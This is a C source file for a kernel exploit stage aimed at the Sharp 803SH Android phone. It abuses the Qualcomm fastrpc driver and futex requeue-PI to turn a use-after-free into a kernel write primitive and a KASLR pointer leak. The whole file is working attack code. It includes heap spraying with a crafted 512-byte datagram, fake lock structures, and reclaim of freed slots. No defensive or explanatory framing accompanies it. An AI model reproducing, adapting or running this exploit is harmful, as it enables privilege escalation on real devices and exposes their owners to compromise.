/*
 * Sharp 803SH (SG803SH) KASLR leak payload, reconstructed from the
 * Hotaru803 KASLR payload.
 *
 * Called by main.c through struct kaslr_job:
 *   dry = 0, refs = 1 - read the fastrpc object and return a kernel pointer.
 *   dry = 1           - place the datagram but skip the futex trigger.
 *   refs = 2 / 3      - safe placement probe / layout self-test.
 *
 * Output is printed to stdout and /data/local/tmp/kaslr.out.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#include "payloads.h"

#define OUT_PATH "/data/local/tmp/kaslr.out"

#define FRPC_IOCTL_INVOKE 0xc0105201u
#define FRPC_IOCTL_PERF   0xc0185209u
#define FRPC_IOCTL_MUNMAP 0xc018520du

#define FUTEX_WAIT_REQUEUE_PI 11
#define FUTEX_CMP_REQUEUE_PI 12
#define FUTEX_LOCK_PI 6

#define FASTRPC_HANDLE 0x5000
#define FAKE_MAP_FD 0x1234
#define SOCKET_BUFFER_BYTES 0x2000
#define PERF_POISON_BYTE 0xcc
#define MUNMAP_FAKE_LEN 0x100

struct frpc_invoke {
    uint32_t handle;
    uint32_t sc;
    void *pra;
};

struct frpc_perf {
    void *data;
    uint32_t numkeys;
    uint32_t pad;
    void *keys;
};

struct perf_data {
    int64_t count;
    int64_t flush;
    int64_t map;
    int64_t copy;
    int64_t link;
    int64_t getargs;
    int64_t putargs;
    int64_t invargs;
    int64_t invoke;
    int64_t tid;
    void *hn_next;
    void *hn_pprev;
};

/* Kernel ABI msghdr, padded so the 64-bit fields match the kernel layout. */
struct raw_msghdr {
    void *msg_name;
    uint32_t msg_namelen;
    uint32_t __pad1;
    void *msg_iov;
    uint64_t msg_iovlen;
    void *msg_control;
    uint64_t msg_controllen;
    uint32_t msg_flags;
    uint32_t __pad2;
};

struct raw_mmsghdr {
    struct raw_msghdr msg_hdr;
    uint32_t msg_len;
    uint32_t __pad;
};

/* The 512-byte datagram that occupies a freed fastrpc slot. */
struct kaslr_payload {
    struct {
        void *next;
        void *pprev;
    } hlist;                    /* 0x000 */
    void *fl;                   /* 0x010 */
    uint64_t pad_18;            /* 0x018 */
    int32_t fd;                 /* 0x020 */
    uint32_t flags;             /* 0x024 */
    uint8_t pad_28[0x38];       /* 0x028..0x05f */
    uint64_t len;               /* 0x060 */
    uint32_t refs;              /* 0x068 */
    uint8_t pad_6c[0xa0];       /* 0x06c..0x10b */
    uint32_t leftmost_tag;      /* 0x10c */
    struct fake_lock lock;      /* 0x110..0x153 */
    uint8_t pad_154[0xac];      /* 0x154..0x1ff */
} __attribute__((packed));

_Static_assert(sizeof(struct kaslr_payload) == 512, "kaslr_payload size");
_Static_assert(offsetof(struct kaslr_payload, hlist.pprev) == 0x08, "payload.hlist.pprev");
_Static_assert(offsetof(struct kaslr_payload, fl) == 0x10, "payload.fl");
_Static_assert(offsetof(struct kaslr_payload, fd) == 0x20, "payload.fd");
_Static_assert(offsetof(struct kaslr_payload, len) == 0x60, "payload.len");
_Static_assert(offsetof(struct kaslr_payload, refs) == 0x68, "payload.refs");
_Static_assert(offsetof(struct kaslr_payload, leftmost_tag) == 0x10c, "payload.leftmost_tag");
_Static_assert(offsetof(struct kaslr_payload, lock) == 0x110, "payload.lock");

/* Prefix of the fastrpc map object returned through the datagram. */
struct kaslr_slot_view {
    uint8_t pad_00[0x10];
    uint64_t fl;                /* 0x10 */
    uint8_t pad_18[0x70];
    uint64_t apps;              /* 0x88 */
} __attribute__((packed));

_Static_assert(offsetof(struct kaslr_slot_view, fl) == 0x10, "slot.fl");
_Static_assert(offsetof(struct kaslr_slot_view, apps) == 0x88, "slot.apps");

static FILE *g_out;
static int g_dgram[2] = {-1, -1};
static struct kaslr_payload payload;
static struct trigger_addr trig_addr;

static volatile uint32_t *f_wait;
static volatile uint32_t *f_pi_target;
static volatile uint32_t *f_pi_chain;
static volatile uint32_t *f_l2;

static volatile int waiter_ready;
static volatile int waiter_waiting;
static volatile int owner_started;
static volatile int in_sendmmsg;

static int sp[2] = {-1, -1};

static void rep(const char *fmt, ...) {
    va_list ap, ap2;
    va_start(ap, fmt);
    va_copy(ap2, ap);
    vprintf(fmt, ap);
    if (g_out) {
        vfprintf(g_out, fmt, ap2);
        fflush(g_out);
    }
    va_end(ap2);
    va_end(ap);
    fflush(stdout);
}

static void onsig(int sig) {
    (void)sig;
    write(2, "USERLAND_SIGNAL\n", 16);
    _exit(42);
}

static uint64_t leak_fl(int *out_fd) {
    int fd = open("/dev/adsprpc-smd", O_RDONLY);
    if (fd < 0)
        return 0;

    struct frpc_invoke inv;
    memset(&inv, 0, sizeof(inv));
    inv.handle = FASTRPC_HANDLE;
    ioctl(fd, FRPC_IOCTL_INVOKE, &inv);

    struct perf_data pd;
    memset(&pd, PERF_POISON_BYTE, sizeof(pd));
    struct frpc_perf perf;
    memset(&perf, 0, sizeof(perf));
    perf.data = &pd;
    if (ioctl(fd, FRPC_IOCTL_PERF, &perf) == 0) {
        uint64_t p = (uint64_t)pd.hn_pprev;
        if (p > 0xfffffeffffffffffULL) {
            *out_fd = fd;
            return p - PERF_NODE_TO_FL_OFFSET;
        }
        rep("[!] hn_pprev=%p is not a kernel address; perf node may be missing, aborting\n", pd.hn_pprev);
    }
    close(fd);
    return 0;
}

static void build_payload(uint64_t fl2, uint64_t slot, int refs) {
    memset(&payload, 0, sizeof(payload));
    payload.hlist.pprev = (void *)(slot + offsetof(struct kaslr_payload, hlist.pprev));
    payload.fl = (void *)fl2;
    payload.fd = FAKE_MAP_FD;
    payload.len = 4096;
    payload.refs = (uint32_t)refs;

    payload.lock.rb_parent_color = 1;
    payload.lock.waiters_rb_node =
        (void *)(slot + offsetof(struct kaslr_payload, lock));
    payload.lock.waiters_leftmost =
        (void *)(slot + offsetof(struct kaslr_payload, leftmost_tag));
    payload.lock.waiter_lock =
        (void *)(slot + offsetof(struct kaslr_payload, lock) +
                 offsetof(struct fake_lock, wait_lock));
    payload.lock.waiter_prio = 100;
}

static void *waiter_thread(void *arg) {
    (void)arg;
    static char big[1 << 20];

    long r = syscall(__NR_futex, f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    rep("[waiter] LOCK_PI(chain)=%ld\n", r);
    __sync_synchronize();
    waiter_ready = 1;
    while (!owner_started)
        usleep(500);
    struct timespec to;
    clock_gettime(CLOCK_MONOTONIC, &to);
    to.tv_sec += 1;
    __sync_synchronize();
    waiter_waiting = 1;
    long w = syscall(__NR_futex, f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &to, f_pi_target, 0);
    int we = w ? errno : 0;
    rep("[waiter] WAIT_REQUEUE_PI returned %ld errno=%d\n", w, we);

    r = syscall(__NR_futex, f_l2, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    rep("[waiter] LOCK_PI(L2)=%ld (became owner)\n", r);
    __sync_synchronize();

    memset(big, 'A', sizeof(big));
    struct iovec iov;
    iov.iov_base = big;
    iov.iov_len = sizeof(big);

    struct raw_mmsghdr mm;
    memset(&mm, 0, sizeof(mm));
    mm.msg_hdr.msg_name = &trig_addr;
    mm.msg_hdr.msg_namelen = sizeof(trig_addr);
    mm.msg_hdr.msg_iov = &iov;
    mm.msg_hdr.msg_iovlen = 1;

    in_sendmmsg = 1;
    rep("[waiter] entering sendmmsg (expected to block)\n");
    fflush(stdout);
    long n = syscall(__NR_sendmmsg, sp[0], &mm, 1, 0);
    int ne = n ? errno : 0;
    rep("[waiter] sendmmsg returned %ld errno=%d\n", n, ne);
    sleep(2);
    return NULL;
}

static void *owner_thread(void *arg) {
    (void)arg;
    long r = syscall(__NR_futex, f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    rep("[owner ] LOCK_PI(pi_target)=%ld\n", r);
    while (!waiter_ready)
        usleep(500);
    __sync_synchronize();
    owner_started = 1;
    syscall(__NR_futex, f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    sleep(6);
    return NULL;
}

static void build_addr(uint64_t fl2, uint64_t slot, int refs) {
    memset(&trig_addr, 0, sizeof(trig_addr));
    trig_addr.family = 2;
    trig_addr.rb_parent = (refs == 3) ? (slot + 0x1c0)
                                      : (fl2 + FRPC_MAPS_FIRST_OFFSET);
    trig_addr.rb_left = (refs == 3) ? (slot + 0x1d0) : slot;
    trig_addr.node = 0x4141414141414141ULL;
    trig_addr.lock = slot + offsetof(struct kaslr_payload, lock) +
                     offsetof(struct fake_lock, wait_lock);
    trig_addr.prio = 139;
}

static int setup_tcp_pair(void) {
    int lfd = socket(AF_INET, SOCK_STREAM, 0);
    if (lfd < 0)
        return -1;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(0x7f000001u);
    sa.sin_port = 0;
    if (bind(lfd, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("bind");
        close(lfd);
        return -1;
    }
    listen(lfd, 1);
    socklen_t slen = sizeof(sa);
    getsockname(lfd, (struct sockaddr *)&sa, &slen);
    sp[0] = socket(AF_INET, SOCK_STREAM, 0);
    if (connect(sp[0], (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("connect");
        close(sp[0]);
        close(lfd);
        return -1;
    }
    sp[1] = accept(lfd, NULL, NULL);
    close(lfd);
    return 0;
}

static int full_trigger(uint64_t fl2, uint64_t A, int refs, int fd2) {
    if (setup_tcp_pair() != 0)
        return 1;

    struct timeval tv;
    tv.tv_sec = 8;
    tv.tv_usec = 0;
    setsockopt(sp[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

    int sndbuf = SOCKET_BUFFER_BYTES;
    setsockopt(sp[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    setsockopt(sp[1], SOL_SOCKET, SO_RCVBUF, &sndbuf, sizeof(sndbuf));

    int flags = fcntl(sp[0], F_GETFL);
    fcntl(sp[0], F_SETFL, flags | O_NONBLOCK);
    char fill[4096];
    memset(fill, 'F', sizeof(fill));
    while (write(sp[0], fill, sizeof(fill)) > 0) {
    }
    fcntl(sp[0], F_SETFL, flags);

    build_addr(fl2, A, refs);

    f_wait = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_wait == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_wait, 0, 4096);
    f_pi_target = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_pi_target == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_pi_target, 0, 4096);
    f_pi_chain = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_pi_chain == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_pi_chain, 0, 4096);
    f_l2 = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_l2 == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_l2, 0, 4096);

    pthread_t tw, to;
    pthread_create(&tw, NULL, waiter_thread, NULL);
    pthread_create(&to, NULL, owner_thread, NULL);
    while (!waiter_waiting || !owner_started)
        usleep(200);
    usleep(50000);

    rep("[4] stage 1: CMP_REQUEUE_PI\n");
    fflush(stdout);
    long r = syscall(__NR_futex, f_wait, FUTEX_CMP_REQUEUE_PI, 1,
                     (void *)1, f_pi_target, 0);
    int re = r < 0 ? errno : 0;
    rep("[4] CMP_REQUEUE_PI=%ld errno=%d\n", r, re);
    sleep(2);

    while (!in_sendmmsg)
        usleep(1000);
    usleep(60000);

    rep("[5] stage 2: LOCK_PI(L2) triggers the chain\n");
    fflush(stdout);
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_sec += 2;
    r = syscall(__NR_futex, f_l2, FUTEX_LOCK_PI, 0, &ts, NULL, 0);
    int le = r < 0 ? errno : 0;
    rep("[5] LOCK_PI(L2)=%ld errno=%d\n", r, le);
    rep("[5] survived => chain completed; fl2->maps.first should now be A\n");
    fflush(stdout);

    unsigned char rbuf[512];
    if (refs == 3) {
        memset(rbuf, 0, sizeof(rbuf));
        ssize_t nr = recv(g_dgram[1], rbuf, sizeof(rbuf), 0x42);
        uint64_t p1d0 = *(uint64_t *)(rbuf + 0x1d0);
        uint64_t p1c8 = *(uint64_t *)(rbuf + 0x1c8);
        uint64_t p118 = *(uint64_t *)(rbuf + 0x118);
        uint64_t exp1c0 = A + 0x1c0;
        uint64_t exp1d0 = A + 0x1d0;
        const char *w1 = (p1d0 == exp1c0) ? "<<== write succeeded" : "(not written)";
        const char *w2 = (p1c8 == exp1d0) ? "<<== write succeeded" : "(not written)";
        int ok = (p1d0 == exp1c0) && (p1c8 == exp1d0);
        rep("[6] recv -> %zd\n", nr);
        rep("[6] payload[0x1C8] = %#llx  expected %#llx  %s\n",
            (unsigned long long)p1c8, (unsigned long long)exp1d0, w2);
        rep("[6] payload[0x1D0] = %#llx  expected %#llx  %s\n",
            (unsigned long long)p1d0, (unsigned long long)exp1c0, w1);
        rep("[6] payload[0x118] = %#llx  (waiter address written by enqueue; should be kernel stack)\n",
            (unsigned long long)p118);
        rep("%s\n", ok ? "[6] selftest passed ==> trigger and fake-lock layout work on device; write primitive is usable"
                       : "[6] selftest failed ==> chain did not reach requeue (or layout is wrong); write did not happen");
        rep("=== selftest complete (no kernel structures touched) ===\n");
        if (g_out)
            fclose(g_out);
        return 0;
    }

    struct {
        uint64_t a;
        uint64_t b;
        uint64_t c;
    } marg;
    marg.a = FAKE_MAP_FD;
    marg.b = 0;
    marg.c = MUNMAP_FAKE_LEN;
    errno = 0;
    int mret = ioctl(fd2, FRPC_IOCTL_MUNMAP, &marg);
    int merr = errno;
    int fd3 = -1, fd3_errno = 0, reclaim_count = 0;
    if (refs != 2) {
        /* Reclaim the freed slot immediately, before any logging/fsync.
         * SLUB can put the slot on a non-current slab, so open a small batch
         * of fastrpc fds and keep them open until one takes the slot. */
        for (int i = 0; i < 32; i++) {
            int fd = open("/dev/adsprpc-smd", O_RDONLY);
            if (fd < 0) {
                fd3_errno = errno;
                break;
            }
            if (i == 0)
                fd3 = fd;
            reclaim_count++;
        }
    }
    rep("[6] refs=%d  MUNMAP_FD -> ret=%ld errno=%d\n", refs, (long)mret, merr);
    if (refs == 2) {
        rep("[6] probe mode result: %s\n",
            mret == 0 ? "[6] fake map found => **write fl2->maps.first = A succeeded**"
                      : "ret!=0 => fake map not found => write did not happen (chain did not reach requeue or was rejected)");
        rep("[6] probe performed no kfree and no hlist_del; safe to repeat\n");
        rep("=== probe complete ===\n");
        if (g_out)
            fclose(g_out);
        return 0;
    }

    rep("[6] if kfree(A) happened, A is now free\n");
    rep("[7] new fd3=%d reclaim_count=%d errno=%d\n", fd3, reclaim_count, fd3_errno);
    memset(rbuf, 0, sizeof(rbuf));
    ssize_t nr = recv(g_dgram[1], rbuf, sizeof(rbuf), 0x42);
    rep("[8] recv -> %zd\n", nr);
    if (nr < 1) {
        rep("[8] recv failed errno=%d\n", errno);
    } else {
        struct kaslr_slot_view view;
        memcpy(&view, rbuf, sizeof(view));
        rep("[*] slot->fl = %#llx\n", (unsigned long long)view.fl);
        rep("[*] off 0x88 = %016llx   (fl->apps)\n", (unsigned long long)view.apps);
        rep("[*] first 32 bytes: ");
        for (int i = 0; i < 32; i++)
            rep("%02x", rbuf[i]);
        rep("\n");
        rep("[*] kernel pointers in the returned object:\n");
        for (int off = 0; off + 8 <= (int)nr; off += 8) {
            uint64_t v = *(uint64_t *)(rbuf + off);
            if ((int64_t)v >> 38 == -2)
                rep("      +0x%03x = %016llx\n", off, (unsigned long long)v);
        }
        if (view.apps >= 0xffffff0000000000ULL)
            rep("[+] KASLR base object %#llx leaked\n", (unsigned long long)view.apps);
        else
            rep("[!] apps was not readable this time\n");
    }
    rep("[*] payload complete; process stays resident to keep the slot alive\n");
    if (g_out)
        fclose(g_out);
    for (;;)
        sleep(60);
}

int kaslr_payload_run(const struct kaslr_job *job) {
    signal(SIGPIPE, SIG_IGN);
    signal(SIGSEGV, onsig);
    signal(SIGBUS, onsig);
    signal(SIGABRT, onsig);
    g_out = fopen(OUT_PATH, "w");

    int dry = job->dry;
    int refs = job->refs;
    if (refs < 1 || refs > 3)
        refs = 1;

    rep("KASLR payload: uid=%d, %s mode, refs=%d\n",
        getuid(), dry ? "dry" : "full", refs);

    int fd2 = -1;
    uint64_t fl2 = leak_fl(&fd2);
    if (!fl2) {
        rep("[!] could not leak fl2\n");
        return 1;
    }
    rep("[*] fl2 = %#llx\n", (unsigned long long)fl2);

    if (g_dgram[0] < 0 && socketpair(AF_UNIX, SOCK_DGRAM, 0, g_dgram) != 0) {
        rep("[!] socketpair failed: %s\n", strerror(errno));
        return 1;
    }

    int fd1 = -1;
    uint64_t A = leak_fl(&fd1);
    if (!A) {
        rep("[!] could not leak fl1\n");
        return 1;
    }
    /* Build the payload before freeing A, then close and send back-to-back
     * with no logging or fsync in the allocation window. */
    build_payload(fl2, A, refs);
    close(fd1);
    ssize_t sent_n = send(g_dgram[0], &payload, sizeof(payload), 0);
    int sent_errno = errno;
    rep("[*] slot A = %#llx\n", (unsigned long long)A);
    if (sent_n != (ssize_t)sizeof(payload)) {
        rep("[!] sending the payload datagram failed: %s\n", strerror(sent_errno));
        return 1;
    }
    rep("[*] payload datagram placed in the freed slot\n");

    if (dry) {
        int ofd = -1;
        uint64_t fl3 = leak_fl(&ofd);
        const char *s = (fl3 == A || fl3 == 0) ? "slot is free (datagram missed)"
                                                : "slot is occupied (datagram landed)";
        rep("[dry] next fastrpc allocation -> %#llx: %s\n",
            (unsigned long long)fl3, s);
        if (ofd >= 0)
            close(ofd);
        return 0;
    }

    return full_trigger(fl2, A, refs, fd2);
}
